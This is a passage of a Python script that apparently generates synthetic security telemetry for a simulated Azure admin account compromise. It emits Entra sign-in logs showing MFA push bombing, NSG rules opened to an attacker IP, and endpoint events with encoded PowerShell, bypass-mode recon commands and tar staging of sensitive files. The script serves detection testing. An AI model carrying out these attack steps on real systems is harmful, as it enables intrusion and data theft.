#!/usr/bin/env python3
"""Compiles Tier 2A Use Case 6 (AZURE_ADMIN_COMPROMISE) against Cymbal Group HQ entities and Default PREBUILT parsers."""

import argparse
import base64
import hashlib
import json
import os
from datetime import datetime, timedelta, timezone

PROTO_DIR = "."

WIN11_OS_VERSION = "10.0.26100.2161"
WIN_SERVER_2022_VER = "10.0 (20348)"
CROWDSTRIKE_CID = "ba40194b2ba51f0ba1e93ba018b310ba"
SYSMON_PROVIDER_GUID = "{5770385F-C22A-43E0-BF4C-06F5698FFBD9}"
ATTACKER_IP = "185.175.208.12"
EXFIL_IP = "198.51.100.88"

POWERSHELL_SHA256 = "8c30612999e2194c257d077d853e5e40a02f2b2c938c56c2f9d854e6375053e1"
TAR_SHA256 = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
CURL_SHA256 = "4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a"
CMD_SHA256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"

INFRA_UUIDS_AND_MACS = {
    "CYM-HQ-DC01": ("f0d3e160-5c7b-4432-a30e-40ec4525379f", "02:42:f0:d3:e1:60", "WINDOWS", "Windows Server 2022"),
    "CYM-IT-JUMP01": ("11f37d0a-552d-4b0f-abbc-6bdf1769255e", "02:42:11:f3:7d:0a", "WINDOWS", "Windows Server 2022"),
}


def fmt_iso_z(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def fmt_sysmon_utc(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]


def det_uuid(seed_str: str) -> str:
    h = hashlib.sha256(seed_str.encode("utf-8")).hexdigest()
    return f"{h[0:8]}-{h[8:12]}-4{h[13:16]}-a{h[17:20]}-{h[20:32]}"


def det_guid_braced(seed_str: str) -> str:
    return "{" + det_uuid(seed_str).upper() + "}"


def det_sha256(seed_str: str) -> str:
    return hashlib.sha256(seed_str.encode("utf-8")).hexdigest()


def det_workspace_numeric_id(uid: str) -> str:
    val = int(hashlib.sha256(f"workspace_id:{uid}".encode("utf-8")).hexdigest()[:18], 16)
    return "1" + str(val).zfill(20)[:20]


def ad_dn_dc_parts(ad_domain: str) -> str:
    return ",".join(f"DC={part}" for part in ad_domain.split("."))


def encode_ps_utf16le(script_text: str) -> str:
    return base64.b64encode(script_text.encode("utf-16le")).decode("ascii")


def build_workspace_user_record(u: dict, all_users: dict, business_units: dict, ts_iso: str) -> dict:
    uid = u["uid"]
    bu_cfg = business_units[u["business_unit"]]
    ws_id = det_workspace_numeric_id(uid)
    etag_hash = hashlib.sha256(f"etag:{uid}:{ts_iso}".encode("utf-8")).hexdigest()[:28]
    mgr_uid = u.get("manager")
    mgr_email = all_users[mgr_uid]["email"] if mgr_uid and mgr_uid in all_users else "alex.a@cymbalgroup.com"

    emails = [{"address": u["email"], "primary": True}]
    if u.get("corporate_alias") and u["corporate_alias"] != u["email"]:
        emails.append({"address": u["corporate_alias"], "primary": False})

    hq_loc = bu_cfg["hq_location"]
    formatted_addr = f"{hq_loc['city']}, {hq_loc['region']}"
    return {
        "kind": "admin#directory#user",
        "id": ws_id,
        "etag": f'"{etag_hash}/cymbal_dir_v1"',
        "primaryEmail": u["email"],
        "name": {
            "givenName": u["given_name"],
            "familyName": u["surname_initial"],
            "fullName": u["display_name"],
        },
        "isAdmin": u["role_pool"] == "hq_it_admins",
        "isDelegatedAdmin": False,
        "lastLoginTime": ts_iso,
        "creationTime": "2025-02-10T14:00:00.000Z",
        "agreedToTerms": True,
        "suspended": False,
        "archived": False,
        "changePasswordAtNextLogin": False,
        "ipWhitelisted": False,
        "languages": [{"languageCode": "en", "preference": "preferred"}],
        "customerId": "C0cymbal01",
        "orgUnitPath": f"/{bu_cfg['display_name']}/{u['department']}",
        "isMailboxSetup": True,
        "isEnrolledIn2Sv": True,
        "isEnforcedIn2Sv": True,
        "includeInGlobalAddressList": True,
        "emails": emails,
        "posixAccounts": [{"username": uid, "primary": True}],
        "organizations": [
            {
                "name": bu_cfg["display_name"],
                "title": u["title"],
                "customType": "",
                "department": u["department"],
                "domain": bu_cfg["primary_domain"],
                "location": u["office"],
                "primary": True,
            }
        ],
        "addresses": [
            {
                "type": "work",
                "formatted": formatted_addr,
                "country": hq_loc["country"],
                "primary": True,
            }
        ],
        "relations": [{"value": mgr_email, "type": "manager"}],
    }


def build_windows_ad_user_record(u: dict, all_users: dict, business_units: dict) -> dict:
    bu_cfg = business_units[u["business_unit"]]
    ad_domain = bu_cfg["ad_domain"]
    dc_dn = ad_dn_dc_parts(ad_domain)
    sid_val = u["ad_sid"]
    dom_sid = "-".join(sid_val.split("-")[:-1])
    mgr_uid = u.get("manager")
    if mgr_uid and mgr_uid in all_users:
        mgr_u = all_users[mgr_uid]
        mgr_bu = business_units[mgr_u["business_unit"]]
        mgr_dn = f"CN={mgr_u['display_name']},OU=Users,{ad_dn_dc_parts(mgr_bu['ad_domain'])}"
    else:
        mgr_dn = f"CN=Alex A.,OU=Executive,{ad_dn_dc_parts('corp.cymbalgroup.com')}"

    return {
        "ObjectClass": "user",
        "ObjectGUID": det_uuid(f"ad_user_guid:{u['uid']}"),
        "SamAccountName": u["ad_samaccountname"],
        "sAMAccountName": u["ad_samaccountname"],
        "UserPrincipalName": f"{u['uid']}@{ad_domain}",
        "GivenName": u["given_name"],
        "Surname": u["surname_initial"],
        "DisplayName": f"{bu_cfg['netbios_domain']}\\{u['uid']}",
        "Name": u["display_name"],
        "EmailAddress": u["email"],
        "mail": u["email"],
        "Department": u["department"],
        "Title": u["title"],
        "Company": bu_cfg["display_name"],
        "Office": u["office"],
        "Enabled": True,
        "DistinguishedName": f"CN={u['display_name']},OU={u['department']},OU=Users,{dc_dn}",
        "Manager": mgr_dn,
        "SID": {
            "BinaryLength": 28,
            "AccountDomainSid": {
                "BinaryLength": 24,
                "AccountDomainSid": dom_sid,
                "Value": dom_sid,
            },
            "Value": sid_val,
        },
    }


def build_windows_ad_computer_record(
    hostname: str,
    fqdn: str,
    ip: str,
    asset_uuid: str,
    bu_key: str,
    os_name: str,
    os_ver: str,
    ou_name: str,
    business_units: dict,
) -> dict:
    bu_cfg = business_units[bu_key]
    ad_domain = bu_cfg["ad_domain"]
    dc_dn = ad_dn_dc_parts(ad_domain)
    dom_sid = "S-1-5-21-3104829101-1940281102-884120501"
    comp_rid = 3100 + int(hashlib.sha256(hostname.encode("utf-8")).hexdigest()[:4], 16) % 6000
    comp_sid = f"{dom_sid}-{comp_rid}"
    return {
        "ObjectClass": "computer",
        "ObjectGUID": asset_uuid,
        "DNSHostName": fqdn,
        "Name": hostname,
        "CN": hostname,
        "SamAccountName": f"{hostname}$",
        "UserPrincipalName": None,
        "Enabled": True,
        "IPv4Address": ip,
        "OperatingSystem": os_name,
        "OperatingSystemVersion": os_ver,
        "DistinguishedName": f"CN={hostname},OU={ou_name},OU=Computers,{dc_dn}",
        "SID": {
            "BinaryLength": 28,
            "AccountDomainSid": {
                "BinaryLength": 24,
                "AccountDomainSid": dom_sid,
                "Value": dom_sid,
            },
            "Value": comp_sid,
        },
    }


def build_udm_entities(
    active_users: list,
    workstation_pairs: list,
    infra_list: list,
    service_accounts: list,
    business_units: dict,
    ts_iso: str,
) -> list:
    records = []

    for ws, owner_u in workstation_pairs:
        ns_list = [owner_u["siem_namespace"]]
        cs_aid = ws["asset_uuid"].replace("-", "")
        dir_id = det_uuid(f"dir_dev:{ws['hostname']}")
        records.append(
            {
                "metadata": {
                    "collected_timestamp": ts_iso,
                    "entity_type": "ASSET",
                    "vendor_name": "CrowdStrike",
                    "product_name": "Falcon Asset Inventory",
                    "base_labels": {"namespaces": ns_list},
                },
                "entity": {
                    "asset": {
                        "hostname": ws["hostname"],
                        "asset_id": f"CrowdStrike:{ws['asset_uuid']}",
                        "product_object_id": ws["asset_uuid"],
                        "ip": [ws["ip"]],
                        "mac": [ws["mac"]],
                        "platform_software": {
                            "platform": "WINDOWS",
                            "platform_version": WIN11_OS_VERSION,
                        },
                        "attribute": {
                            "labels": [
                                {"key": "business_unit", "value": ws["business_unit"]},
                                {"key": "fqdn", "value": ws["fqdn"]},
                                {"key": "crowdstrike_agent_id", "value": cs_aid},
                                {"key": "directory_device_id", "value": dir_id},
                                {"key": "owner_uid", "value": owner_u["uid"]},
                            ]
                        },
                    },
                    "domain": {"name": ws["fqdn"]},
                },
            }
        )

    for inf in infra_list:
        h = inf["hostname"]
        uuid_val, mac_val, plat_str, os_ver = INFRA_UUIDS_AND_MACS[h]
        records.append(
            {
                "metadata": {
                    "collected_timestamp": ts_iso,
                    "entity_type": "ASSET",
                    "vendor_name": "Cymbal CMDB",
                    "product_name": "Infrastructure Asset Registry",
                    "base_labels": {"namespaces": ["cymbal-hq"]},
                },
                "entity": {
                    "asset": {
                        "hostname": h,
                        "asset_id": f"Infra:{uuid_val}",
                        "product_object_id": uuid_val,
                        "ip": [inf["ip"]],
                        "mac": [mac_val],
                        "platform_software": {
                            "platform": plat_str,
                            "platform_version": os_ver,
                        },
                        "attribute": {
                            "labels": [
                                {"key": "business_unit", "value": inf["business_unit"]},
                                {"key": "fqdn", "value": inf["fqdn"]},
                                {"key": "role", "value": inf["role"]},
                                {"key": "criticality", "value": inf["criticality"]},
                            ]
                        },
                    },
                    "domain": {"name": inf["fqdn"]},
                },
            }
        )

    for u in active_users:
        bu_cfg = business_units[u["business_unit"]]
        dom_prefix = bu_cfg["netbios_domain"]
        emails = [u["email"]]
        if u.get("corporate_alias") and u["corporate_alias"] != u["email"]:
            emails.append(u["corporate_alias"])
        records.append(
            {
                "metadata": {
                    "collected_timestamp": ts_iso,
                    "entity_type": "USER",
                    "vendor_name": "Google",
                    "product_name": "Google Workspace Directory",
                    "base_labels": {"namespaces": [u["siem_namespace"]]},
                },
                "entity": {
                    "user": {
                        "userid": u["uid"],
                        "user_display_name": f"{dom_prefix}\\{u['uid']}",
                        "first_name": u["given_name"],
                        "last_name": u["surname_initial"],
                        "email_addresses": emails,
                        "title": u["title"],
                        "department": [u["department"]],
                        "windows_sid": u["ad_sid"],
                        "product_object_id": det_uuid(f"entra_user:{u['uid']}"),
                        "attribute": {
                            "labels": [
                                {"key": "role_pool", "value": u["role_pool"]},
                                {"key": "primary_workstation", "value": u["primary_workstation"]},
                                {"key": "office", "value": u["office"]},
                                {"key": "cross_bu_scope", "value": u["cross_bu_scope"]},
                            ]
                        },
                    }
                },
            }
        )

    for sa in service_accounts:
        records.append(
            {
                "metadata": {
                    "collected_timestamp": ts_iso,
                    "entity_type": "USER",
                    "vendor_name": "Microsoft",
                    "product_name": "Entra ID Directory",
                    "base_labels": {"namespaces": [sa["siem_namespace"]]},
                },
                "entity": {
                    "user": {
                        "userid": sa["principal_id"],
                        "user_display_name": "Cymbal Group Hybrid Entra DirSync",
                        "email_addresses": [sa["principal_id"]],
                        "title": sa["type"],
                        "department": [sa["business_unit"]],
                        "product_object_id": sa["app_id"],
                    }
                },
            }
        )

    return records


def build_azure_ad_events(
    victim_u: dict,
    peer_admins: list,
    peer_ws_map: dict,
    dirsync_sa: dict,
    dc_asset: dict,
    t0: datetime,
    cycle_num: int,
    salt: str,
) -> list:
    events = []
    tenant_id = "cymbalgroup.onmicrosoft.com"
    victim_entra_id = det_uuid(f"entra_user:{victim_u['uid']}")
    mfa_corr_id = det_uuid(f"mfa_storm_corr:{cycle_num}:{salt}")

    # 1. Baseline clean Entra ID sign-ins from 3 peer HQ IT admins and DirSync service principal
    for idx, peer_u in enumerate(peer_admins):
        peer_ws = peer_ws_map[peer_u["primary_workstation"]]
        peer_entra_id = det_uuid(f"entra_user:{peer_u['uid']}")
        for step in range(3):
            ev_dt = t0 + timedelta(seconds=10 + idx * 140 + step * 35)
            events.append(
                (
                    ev_dt,
                    {
                        "time": fmt_iso_z(ev_dt),
                        "tenantId": tenant_id,
                        "category": "SignInLogs",
                        "operationName": "Sign-in activity",
                        "resultType": "0",
                        "resultDescription": "Sign-in was successful.",
                        "activityDisplayName": "Sign-in activity",
                        "id": det_uuid(f"peer_signin:{cycle_num}:{peer_u['uid']}:{step}"),
                        "correlationId": det_uuid(f"peer_corr:{cycle_num}:{peer_u['uid']}:{step}"),
                        "properties": {
                            "ipAddress": peer_ws["ip"],
                            "userPrincipalName": peer_u["email"],
                            "userDisplayName": peer_u["display_name"],
                            "userId": peer_entra_id,
                            "appDisplayName": "Azure Portal",
                            "resourceDisplayName": "Windows Azure Service Management API",
                            "riskLevelDuringSignIn": "none",
                            "status": {
                                "errorCode": 0,
                                "failureReason": "MFA completed in Azure AD",
                            },
                            "authenticationRequirement": "multiFactorAuthentication",
                            "isInteractive": True,
                        },
                    },
                )
            )

    # DirSync service principal baseline sign-ins from CYM-HQ-DC01 (10.100.20.10)
    for step in range(3):
        ev_dt = t0 + timedelta(seconds=45 + step * 180)
        events.append(
            (
                ev_dt,
                {
                    "time": fmt_iso_z(ev_dt),
                    "tenantId": tenant_id,
                    "category": "SignInLogs",
                    "operationName": "Sign-in activity",
                    "resultType": "0",
                    "resultDescription": "Sign-in was successful.",
                    "activityDisplayName": "Sign-in activity",
                    "id": det_uuid(f"dirsync_signin:{cycle_num}:{step}"),
                    "correlationId": det_uuid(f"dirsync_corr:{cycle_num}:{step}"),
                    "properties": {
                        "ipAddress": dc_asset["ip"],
                        "userPrincipalName": dirsync_sa["principal_id"],
                        "userDisplayName": "Cymbal Group Hybrid Entra DirSync",
                        "userId": dirsync_sa["app_id"],
                        "appDisplayName": "Microsoft Entra Connect Sync",
                        "resourceDisplayName": "Microsoft Graph",
                        "riskLevelDuringSignIn": "none",
                        "status": {
                            "errorCode": 0,
                            "failureReason": "Service principal token issued",
                        },
                        "authenticationRequirement": "singleFactorAuthentication",
                        "isInteractive": False,
                    },
                },
            )
        )

    # 2. Stage 1: Attacker MFA push bombing (24 rapid denied MFA prompts over 9 minutes from 185.175.208.12)
    target_apps = [
        "Microsoft Azure CLI",
        "Azure Portal",
        "Microsoft Graph Explorer",
        "Microsoft Entra Admin Center",
    ]
    for i in range(24):
        ev_dt = t0 + timedelta(seconds=15 + i * 21)
        app_name = target_apps[i % len(target_apps)]
        events.append(
            (
                ev_dt,
                {
                    "time": fmt_iso_z(ev_dt),
                    "tenantId": tenant_id,
                    "category": "SignInLogs",
                    "operationName": "Sign-in activity",
                    "resultType": "50074",
                    "resultDescription": "StrongAuthUserAuthNRequiredInterrupt - User did not pass MFA challenge due to denied prompt.",
                    "activityDisplayName": "Sign-in activity",
                    "id": det_uuid(f"mfa_refused:{cycle_num}:{salt}:{i}"),
                    "correlationId": mfa_corr_id,
                    "properties": {
                        "ipAddress": ATTACKER_IP,
                        "userPrincipalName": victim_u["email"],
                        "userDisplayName": victim_u["display_name"],
                        "userId": victim_entra_id,
                        "appDisplayName": app_name,
                        "resourceDisplayName": "Windows Azure Service Management API",
                        "riskLevelDuringSignIn": "high",
                        "status": {
                            "errorCode": 50074,
                            "failureReason": "StrongAuthUserAuthNRequiredInterrupt - User declined the authentication request",
                            "additionalDetails": "MFA denied via Microsoft Authenticator push notification",
                        },
                        "authenticationRequirement": "multiFactorAuthentication",
                        "authenticationDetails": [
                            {"authenticationStep": 1, "authenticationMethod": "Password", "succeeded": True},
                            {
                                "authenticationStep": 2,
                                "authenticationMethod": "Microsoft Authenticator",
                                "succeeded": False,
                                "failureReason": "User declined the authentication request",
                            },
                        ],
                        "isInteractive": True,
                    },
                },
            )
        )

    # At T+09m15s, victim accepts the push notification and attacker logs into Azure Portal & Azure CLI
    for s_idx, app_name in enumerate(["Azure Portal", "Microsoft Azure CLI"]):
        ev_dt = t0 + timedelta(minutes=9, seconds=15 + s_idx * 12)
        events.append(
            (
                ev_dt,
                {
                    "time": fmt_iso_z(ev_dt),
                    "tenantId": tenant_id,
                    "category": "SignInLogs",
                    "operationName": "Sign-in activity",
                    "resultType": "0",
                    "resultDescription": "Sign-in was successful.",
                    "activityDisplayName": "Sign-in activity",
                    "id": det_uuid(f"mfa_accepted:{cycle_num}:{salt}:{s_idx}"),
                    "correlationId": mfa_corr_id,
                    "properties": {
                        "ipAddress": ATTACKER_IP,
                        "userPrincipalName": victim_u["email"],
                        "userDisplayName": victim_u["display_name"],
                        "userId": victim_entra_id,
                        "appDisplayName": app_name,
                        "resourceDisplayName": "Windows Azure Service Management API",
                        "riskLevelDuringSignIn": "high",
                        "status": {
                            "errorCode": 0,
                            "failureReason": "MFA completed in Azure AD",
                            "additionalDetails": "MFA satisfied via Microsoft Authenticator push notification",
                        },
                        "authenticationRequirement": "multiFactorAuthentication",
                        "authenticationDetails": [
                            {"authenticationStep": 1, "authenticationMethod": "Password", "succeeded": True},
                            {"authenticationStep": 2, "authenticationMethod": "Microsoft Authenticator", "succeeded": True},
                        ],
                        "isInteractive": True,
                    },
                },
            )
        )

    # 3. Stage 2: Attacker modifies Azure Network Security Group rules (T+11m to T+15m)
    nsg_corr_id = det_uuid(f"nsg_corr:{cycle_num}:{salt}")
    nsg_rules = [
        ("Allow-Attacker-RDP-3389", "3389", 100, "Allow", "Microsoft.Network/networkSecurityGroups/securityRules/write", "Update Security Rule"),
        ("Allow-Attacker-WinRM-5986", "5986", 101, "Allow", "Microsoft.Network/networkSecurityGroups/securityRules/write", "Update Security Rule"),
        ("Allow-Attacker-SMB-445", "445", 102, "Allow", "Microsoft.Network/networkSecurityGroups/securityRules/write", "Update Security Rule"),
        ("Allow-Attacker-SSH-22", "22", 103, "Allow", "Microsoft.Network/networkSecurityGroups/securityRules/write", "Update Security Rule"),
        (f"Allow-Custom-C2-8443-{salt}", "8443", 104, "Allow", "Microsoft.Network/networkSecurityGroups/securityRules/write", "Update Security Rule"),
        ("Deny-Inbound-Legacy-Management", "23", 200, "Deny", "Microsoft.Network/networkSecurityGroups/securityRules/delete", "Delete Security Rule"),
    ]
    for r_idx, (r_name, d_port, prio, access_type, op_name, act_disp) in enumerate(nsg_rules):
        ev_dt = t0 + timedelta(minutes=11, seconds=10 + r_idx * 35)
        res_id = (
            f"/subscriptions/sub-cymbal-hq-hybrid-01/resourceGroups/rg-cymbal-hq-network"
            f"/providers/Microsoft.Network/networkSecurityGroups/cymbal-hq-prod-nsg/securityRules/{r_name}"
        )
        events.append(
            (
                ev_dt,
                {
                    "time": fmt_iso_z(ev_dt),
                    "tenantId": tenant_id,
                    "category": "NetworkSecurityGroups",
                    "operationName": op_name,
                    "resultType": "Success",
                    "resultDescription": f"Security rule {r_name} ({access_type} TCP/{d_port}) modified on cymbal-hq-prod-nsg.",
                    "activityDisplayName": act_disp,
                    "id": det_uuid(f"nsg_rule:{cycle_num}:{salt}:{r_idx}"),
                    "correlationId": nsg_corr_id,
                    "properties": {
                        "callerIpAddress": ATTACKER_IP,
                        "caller": victim_u["email"],
                        "userPrincipalName": victim_u["email"],
                        "userDisplayName": victim_u["display_name"],
                        "userId": victim_entra_id,
                        "deviceDetail": {
                            "displayName": peer_ws_map[victim_u["primary_workstation"]]["hostname"],
                            "deviceId": peer_ws_map[victim_u["primary_workstation"]]["asset_uuid"],
                            "operatingSystem": "Windows 11 Enterprise",
                            "trustType": "Hybrid Azure AD joined",
                            "isManaged": True,
                            "isCompliant": True,
                        },
                        "EventData": {
                            "SubjectUserName": victim_u["uid"],
                            "SubjectUserSid": victim_u["ad_sid"],
                            "SubjectDomainName": "CYMBAL",
                        },
                        "resourceId": res_id,
                        "resourceType": "Microsoft.Network/networkSecurityGroups/securityRules",
                        "resourceName": r_name,
                        "operationResult": "Success",
                        "status": {"value": "Succeeded"},
                        "eventData": {
                            "requestUri": f"https://management.azure.com{res_id}?api-version=2023-09-01",
                            "properties": {
                                "access": access_type,
                                "direction": "Inbound",
                                "priority": prio,
                                "protocol": "Tcp",
                                "sourceAddressPrefix": ATTACKER_IP,
                                "sourcePortRange": "*",
                                "destinationAddressPrefix": "10.100.10.0/24",
                                "destinationPortRange": d_port,
                                "name": r_name,
                            },
                        },
                    },
                },
            )
        )

    events.sort(key=lambda x: x[0])
    return [e[1] for e in events]


def build_endpoint_edr_and_sysmon_events(
    victim_u: dict,
    victim_ws: dict,
    peer_admins: list,
    peer_ws_map: dict,
    t0: datetime,
    cycle_num: int,
    salt: str,
) -> tuple:
    cs_events = []
    sys_events = []

    uid = victim_u["uid"]
    user_sid = victim_u["ad_sid"]
    hostname = victim_ws["hostname"]
    host_ip = victim_ws["ip"]
    cs_aid = victim_ws["asset_uuid"].replace("-", "")
    ad_user_str = f"CYMBAL\\{uid}"
    logon_guid = det_guid_braced(f"logon_guid:{cycle_num}:{uid}")
    explorer_pguid = det_guid_braced(f"explorer_pguid:{cycle_num}:{uid}")
    explorer_pid = "3840"
    rec_num = 24000 + cycle_num * 1000

    def add_process_pair(dt_ev: datetime, pid_str: str, ppid_str: str, pguid: str, ppguid: str, img: str, p_img: str, p_cmd: str, cmd: str, sha256_val: str, rule_name: str, desc: str, orig_fn: str, target_host=None, target_uid=None, target_sid=None, target_ip=None, target_aid=None):
        nonlocal rec_num
        rec_num += 1
        h_use = target_host or hostname
        u_use = target_uid or uid
        sid_use = target_sid or user_sid
        ip_use = target_ip or host_ip
        aid_use = target_aid or cs_aid
        epoch_ms = str(int(dt_ev.timestamp() * 1000))
        epoch_s = str(int(dt_ev.timestamp()))
        p_base = p_img.split("\\")[-1]

        cs_events.append(
            (
                dt_ev,
                {
                    "aid": aid_use,
                    "cid": CROWDSTRIKE_CID,
                    "event_platform": "Win",
                    "event_simpleName": "ProcessRollup2",
                    "id": det_uuid(f"cs_proc:{cycle_num}:{rec_num}"),
                    "timestamp": epoch_ms,
                    "ContextTimeStamp": epoch_s,
                    "ComputerName": h_use,
                    "hostname": h_use,
                    "UserName": u_use,
                    "UserSid": sid_use,
                    "aip": ip_use,
                    "LocalAddressIP4": ip_use,
                    "SHA256HashData": sha256_val,
                    "ImageFileName": img,
                    "CommandLine": cmd,
                    "ParentBaseFileName": p_base,
                    "SourceProcessId": ppid_str,
                    "TargetProcessId": pid_str,
                    "RawProcessId": pid_str,
                    "IntegrityLevel": "High",
                },
            )
        )

        sys_events.append(
            (
                dt_ev,
                {
                    "UtcTime": fmt_sysmon_utc(dt_ev),
                    "Hostname": h_use,
                    "EventID": 1,
                    "SourceName": "Microsoft-Windows-Sysmon",
                    "ProviderGuid": SYSMON_PROVIDER_GUID,
                    "Level": "Information",
                    "RecordNumber": str(rec_num),
                    "RuleName": rule_name,
                    "ProcessGuid": pguid,
                    "ProcessId": pid_str,
                    "Image": img,
                    "FileVersion": WIN11_OS_VERSION,
                    "Description": desc,
                    "Product": "Microsoft Windows Operating System",
                    "Company": "Microsoft Corporation",
                    "OriginalFileName": orig_fn,
                    "CommandLine": cmd,
                    "CurrentDirectory": f"C:\\Users\\{u_use}\\Documents\\",
                    "User": f"CYMBAL\\{u_use}",
                    "LogonGuid": logon_guid,
                    "LogonId": "0x42567B",
                    "TerminalSessionId": "1",
                    "IntegrityLevel": "High",
                    "Hashes": f"SHA256={sha256_val}",
                    "ParentProcessGuid": ppguid,
                    "ParentProcessId": ppid_str,
                    "ParentImage": p_img,
                    "ParentCommandLine": p_cmd,
                    "ParentUser": f"CYMBAL\\{u_use}",
                    "Category": "Process Create (rule: ProcessCreate)",
                },
            )
        )

    # Baseline peer admin workstation activity (1 process launch per peer admin so every ENTITIES workstation is exercised)
    for idx, peer_u in enumerate(peer_admins):
        peer_ws = peer_ws_map[peer_u["primary_workstation"]]
        p_dt = t0 + timedelta(minutes=4 + idx * 3, seconds=15)
        add_process_pair(
            dt_ev=p_dt,
            pid_str=str(4100 + idx * 10),
            ppid_str="3200",
            pguid=det_guid_braced(f"peer_pguid:{cycle_num}:{peer_u['uid']}"),
            ppguid=det_guid_braced(f"peer_ppguid:{cycle_num}:{peer_u['uid']}"),
            img="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            p_img="C:\\Windows\\explorer.exe",
            p_cmd="C:\\Windows\\explorer.exe",
            cmd='C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -Command "Get-AzSubscription | Select-Object Name, Id, State"',
            sha256_val=POWERSHELL_SHA256,
            rule_name="technique_id=T1059.001,technique_name=PowerShell",
            desc="Windows PowerShell",
            orig_fn="PowerShell.EXE",
            target_host=peer_ws["hostname"],
            target_uid=peer_u["uid"],
            target_sid=peer_u["ad_sid"],
            target_ip=peer_ws["ip"],
            target_aid=peer_ws["asset_uuid"].replace("-", ""),
        )

    # Stage 3A: Encoded PowerShell & host reconnaissance on victim admin workstation (T+17m to T+19m)
    ps_main_pid = "4820"
    ps_main_pguid = det_guid_braced(f"ps_main:{cycle_num}:{salt}")
    ps_raw_script = (
        f"$StageDir = 'C:\\Users\\{uid}\\Documents\\SensitivePDFs'; "
        f"Get-ComputerInfo | Select-Object CsName, CsDomain, OsName; "
        f"Get-ChildItem -Path $StageDir -Filter *.pdf | Select-Object Name, Length"
    )
    ps_b64 = encode_ps_utf16le(ps_raw_script)
    ps_main_cmd = f"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoP -Sta -W 1 -EncodedCommand {ps_b64}"

    add_process_pair(
        dt_ev=t0 + timedelta(minutes=17, seconds=10),
        pid_str=ps_main_pid,
        ppid_str=explorer_pid,
        pguid=ps_main_pguid,
        ppguid=explorer_pguid,
        img="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        p_img="C:\\Windows\\explorer.exe",
        p_cmd="C:\\Windows\\explorer.exe",
        cmd=ps_main_cmd,
        sha256_val=POWERSHELL_SHA256,
        rule_name="technique_id=T1059.001,technique_name=PowerShell",
        desc="Windows PowerShell",
        orig_fn="PowerShell.EXE",
    )

    recon_cmds = [
        'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -exec Bypass -command "whoami /all"',
        'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -exec Bypass -command "Get-LocalGroupMember -Group Administrators | Select Name, SID, PrincipalSource"',
        'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -exec Bypass -command "Get-NetIPAddress | Select IPAddress, InterfaceAlias, AddressFamily"',
        'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -exec Bypass -command "Get-NetFirewallRule -Action Allow | Select DisplayName, Enabled, Direction"',
        f'C:\\Windows\\System32\\cmd.exe /c dir C:\\Users\\{uid}\\Documents\\SensitivePDFs\\',
    ]
    for r_idx, r_cmd in enumerate(recon_cmds):
        is_cmd = "cmd.exe" in r_cmd
        add_process_pair(
            dt_ev=t0 + timedelta(minutes=17, seconds=35 + r_idx * 20),
            pid_str=str(4900 + r_idx),
            ppid_str=ps_main_pid,
            pguid=det_guid_braced(f"recon_pguid:{cycle_num}:{salt}:{r_idx}"),
            ppguid=ps_main_pguid,
            img="C:\\Windows\\System32\\cmd.exe" if is_cmd else "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            p_img="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            p_cmd=ps_main_cmd,
            cmd=r_cmd,
            sha256_val=CMD_SHA256 if is_cmd else POWERSHELL_SHA256,
            rule_name="technique_id=T1083,technique_name=File_And_Directory_Discovery" if is_cmd else "technique_id=T1059.001,technique_name=PowerShell",
            desc="Windows Command Processor" if is_cmd else "Windows PowerShell",
            orig_fn="Cmd.Exe" if is_cmd else "PowerShell.EXE",
        )

    # Stage 3B: tar.exe archive staging of Cymbal Group HQ crown-jewel files (T+20m to T+22m)
    archive_specs = [
        (
            f"Cymbal_HQ_MA_Valuation_{salt}_part1.zip",
            f"C:\\Users\\{uid}\\Documents\\SensitivePDFs\\",
            "5248192",
            [
                f"Project_Northstar_MA_Target_Valuation_{salt}.pdf",
                f"Cymbal_Board_Audit_Committee_Deck_Q4_{salt}.pdf",
            ],
        ),
        (
            f"Cymbal_HQ_Treasury_Keys_{salt}_part2.zip",
            f"C:\\Users\\{uid}\\Documents\\FinanceReports\\",
            "3891200",
            [
                f"Cymbal_Bank_Treasury_Integration_Roadmap_{salt}.pdf",
                f"Entra_Hybrid_DirSync_Recovery_Plan_{salt}.pdf",
            ],
        ),
        (
            f"Cymbal_HQ_Exec_Comp_{salt}_part3.zip",
            f"C:\\Users\\{uid}\\Documents\\LegalDocs\\",
            "4194304",
            [
                f"Payroll_Executive_Comp_FY2026_{salt}.pdf",
                f"Altostrat_Master_Services_Agreement_{salt}.pdf",
            ],
        ),
    ]

    staged_archives = []
    for a_idx, (zip_name, src_folder, sz_str, pdf_list) in enumerate(archive_specs):
        tar_dt = t0 + timedelta(minutes=20, seconds=10 + a_idx * 40)
        tar_pid = str(5200 + a_idx * 10)
        tar_pguid = det_guid_braced(f"tar_pguid:{cycle_num}:{salt}:{a_idx}")
        zip_path = f"C:\\Users\\{uid}\\Documents\\{zip_name}"
        zip_sha = det_sha256(f"zip_sha256:{cycle_num}:{salt}:{zip_name}")
        tar_cmd = f"C:\\Windows\\System32\\tar.exe -cvf {zip_path} {src_folder}"

        add_process_pair(
            dt_ev=tar_dt,
            pid_str=tar_pid,
            ppid_str=ps_main_pid,
            pguid=tar_pguid,
            ppguid=ps_main_pguid,
            img="C:\\Windows\\System32\\tar.exe",
            p_img="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            p_cmd=ps_main_cmd,
            cmd=tar_cmd,
            sha256_val=TAR_SHA256,
            rule_name="technique_id=T1005,technique_name=Data_Compression",
            desc="Tape Archiver",
            orig_fn="tar.exe",
        )

        # File creation event 4 seconds later (CS_EDR ZipFileWritten + Sysmon EventID 11)
